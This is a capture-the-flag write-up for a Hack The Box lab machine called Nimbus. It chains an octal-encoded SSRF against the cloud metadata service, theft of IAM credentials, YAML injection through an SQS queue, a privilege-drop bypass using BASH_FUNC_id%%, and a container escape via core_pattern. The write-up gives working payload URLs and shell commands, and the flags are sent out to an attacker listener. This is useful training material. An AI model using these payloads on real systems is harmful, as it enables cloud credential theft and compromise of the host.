```bash
sudo tee -a /etc/hosts <<EOF
<target-ip>  nimbus.htb aws.nimbus.htb floci
EOF
pip3 install boto3 pyyaml
python3 nimbusexploit.py <YOUR_VPN_IP> --target <TARGET_IP> --port 2222
```


HTB Nimbus – Full Exploit Writeup
Introduction
This document details the complete discovery and exploitation process for the HTB machine Nimbus. The attack chain starts from a simple web application SSRF, progresses through IAM credential theft, SQS message injection, insecure YAML deserialization, and culminates in a container escape using the Linux kernel’s core_pattern usermode‑helper. The final goal is obtaining both the unprivileged user flag and the root flag.

1. Initial Reconnaissance
The first step in any penetration test is enumeration. A port scan reveals an open HTTP service on port 80, running Nginx, and SSH on port 22. Browsing to the web application shows a job management interface with features like job creation, preview, and submission.

The endpoint that immediately stands out is /jobs/preview. It accepts a POST parameter url and then fetches the content of that URL, displaying the raw response inside a <pre> block. This is a classic Server‑Side Request Forgery (SSRF) primitive.

1.1. Manual Testing
Manually testing the SSRF with a simple external URL (e.g., https://example.com) confirms that the application makes an outbound request and renders the result. The next step is to test for internal host access, specifically the AWS Instance Metadata Service (IMDS) which is commonly available at 169.254.169.254.

2. SSRF Bypass
Initial attempts to use 169.254.169.254 are blocked. The error message or response indicates that the application has a filter that checks for the presence of the string 169.254.169.254 in the URL. This is a naive string‑based filter.

Bypass technique: IPv4 addresses can be represented in various formats. The octal representation of 169.254.169.254 is 0251.0376.0251.0376. When the URL is parsed by the underlying networking stack, it resolves to the same IP. Since the filter only looks for the literal decimal string, the octal version passes through.

Additionally, the application appears to require the URL to end with .yaml (or contain it). Appending ?a=test.yaml satisfies this check without affecting the actual request path. The final SSRF payload becomes:

text
http://0251.0376.0251.0376/latest/meta-data/iam/security-credentials/nimbus-web-role?a=test.yaml
This request returns the IAM credentials for the nimbus-web-role role, in the standard AWS IMDS JSON format.

3. Credential Extraction and Service Discovery
The SSRF response is rendered inside the <pre> tag. Parsing it reveals the AccessKeyId, SecretAccessKey, Token, and an expiration timestamp. These credentials are now in our possession and are valid for a limited time.

3.1. Enumerating AWS Services via LocalStack
The target environment includes a LocalStack instance accessible via the hostname aws.nimbus.htb. Using the stolen credentials, we can interact with this LocalStack instance to discover which services are available and what permissions the role has.

Using the AWS CLI or boto3, we first confirm the identity:

bash
aws --endpoint-url http://aws.nimbus.htb sts get-caller-identity
This returns the ARN of the nimbus-web-role. Next, we list SQS queues:

bash
aws --endpoint-url http://aws.nimbus.htb sqs list-queues
The output shows a queue named nimbus-jobs with a URL like http://aws.nimbus.htb/847219365028/nimbus-jobs.

The presence of an SQS queue suggests that a worker process consumes messages from it. The name nimbus-jobs and the earlier .yaml suffix requirement hint that the worker expects YAML payloads.

4. SQS Message Injection
With the queue URL known, we can send a test message. The application likely uses yaml.load() in the worker to deserialize the incoming message. yaml.load() in Python is notoriously unsafe if used without a safe loader, as it can instantiate arbitrary Python objects and execute code.

4.1. Crafting the Malicious YAML
We construct a YAML payload that includes a script field. The worker is expected to execute the contents of this field using python3 -c. To avoid issues with quoting and special characters, we base64‑encode a Python script and embed it in the YAML:

yaml
name: privesc
script: import base64;exec(base64.b64decode('...').decode())
When the worker processes this message, it will run our script, giving us remote code execution inside the worker container.

5. Worker Payload
The Python script executed on the worker must accomplish two tasks:

Exfiltrate user.txt – locate the user flag (likely in /root/ or /home/*/user.txt), base64‑encode it, and send it to our callback listener.

Escalate privileges and escape the container – create a privileged CodeBuild container and use kernel features to break out to the host.

The worker environment has access to the internal LocalStack network. The CodeBuild endpoint is at http://floci:4566. Using boto3 with hardcoded credentials (test/test, which LocalStack accepts by default), we can create a CodeBuild project and start a build.

5.1. Creating the CodeBuild Project
The CodeBuild project is defined with:

image: floci/floci:latest – a custom image that attempts to drop root privileges by checking the output of the id command.

privilegedMode: true – grants the container powerful capabilities, including the ability to mount filesystems and modify kernel parameters.

5.2. Bypassing the Privilege Drop
The floci/floci entrypoint script is written in bash. It runs id to check if the effective UID is 0; if so, it drops to a non‑root user. We can override the id command by setting the environment variable BASH_FUNC_id%% to a bash function that prints uid=1000. This is a known technique to fool bash scripts that rely on command substitution.

In the CodeBuild start_build call, we add:

json
environmentVariablesOverride: [
    {"name": "BASH_FUNC_id%%", "value": "() { echo uid=1000; }", "type": "PLAINTEXT"}
]
When the entrypoint executes id, bash will invoke the function and return uid=1000, so the script skips the privilege drop and the container continues running as real UID 0.

6. Container Escape via Core Pattern
With a privileged root container, we can attempt to escape to the host kernel. The Linux kernel provides a mechanism called core_pattern – when a program crashes, the kernel can execute a user‑specified program to handle the core dump. If the core pattern starts with a pipe (|), the kernel executes the program with root privileges.

6.1. Finding the Overlay Upperdir
The container’s filesystem is an overlay of layers from the host. The writable layer (where our changes are stored) is on the host at a path that can be found by inspecting /proc/self/mountinfo:

bash
UDIR=$(sed -n 's/.*upperdir=\([^,]*\).*/\1/p' /proc/self/mountinfo | head -1)
This gives us the host path of the container’s upper directory.

6.2. Writing the Host Script
Any file we write inside the container at /exploit_root.sh will actually be written to $UDIR/exploit_root.sh on the host, because the container’s root is an overlay. We create a shell script that reads /root/root.txt and writes it to $UDIR/rootflag.txt:

bash
printf '#!/bin/sh\ncat /root/root.txt > %s/rootflag.txt\nchmod 777 %s/rootflag.txt\n' "$UDIR" "$UDIR" > /exploit_root.sh
chmod +x /exploit_root.sh
6.3. Setting Core Pattern
We write the path to our host script into the global core_pattern:

bash
echo "|${UDIR}/exploit_root.sh" > /proc/sys/kernel/core_pattern
Now, whenever any process crashes (including our container’s bash), the kernel will execute our script as root on the host.

6.4. Triggering a Crash
We force a segmentation fault by sending a SIGSEGV signal to the current bash shell:

bash
ulimit -c unlimited
bash -c 'kill -11 $$'
The kernel then runs /exploit_root.sh on the host, which reads the real /root/root.txt and writes it to $UDIR/rootflag.txt, making it visible inside the container.

6.5. Exfiltrating the Root Flag
After a short sleep, the container reads rootflag.txt, base64‑encodes it, and sends it to our HTTP listener via a POST request to /root. The user flag is exfiltrated earlier via a similar POST to /user.

7. Callback Listener
The attacker runs a simple HTTP server that listens for POST requests. It decodes the base64‑encoded flag values and prints them. The listener is designed to ignore NOTFOUND values to prevent overwriting a valid flag if multiple callbacks occur.

8. Full Exploit Flow Summary
SSRF – Bypass the IP filter using octal encoding and fetch IAM credentials for nimbus-web-role.

IAM Credentials – Use them to authenticate with LocalStack’s SQS service.

SQS Injection – Send a malicious YAML message to the nimbus-jobs queue.

Worker RCE – The worker unsafely deserializes the YAML and executes our Python script.

CodeBuild Privileged Container – Inside the worker, create a privileged CodeBuild project and start a build, using BASH_FUNC_id%% to bypass UID drop.

Core Pattern Escape – Find the overlay upperdir, write a host script, set core_pattern, crash the shell.

Host Execution – The kernel executes our script as root, reads root.txt, and makes it available in the container.

Exfiltration – The container sends both user.txt and root.txt to the attacker’s listener.

9. Why the Chain Works
SSRF leaks AWS credentials that grant SQS and CodeBuild permissions.

Insecure YAML loading in the worker allows arbitrary Python execution.

Privileged CodeBuild container provides the necessary capabilities to interact with /proc/sys/kernel/core_pattern.

core_pattern usermode‑helper is a known container escape technique when the container is root and has CAP_SYS_ADMIN.

BASH_FUNC_id%% is a clever trick to fool the entrypoint into keeping the container as root.

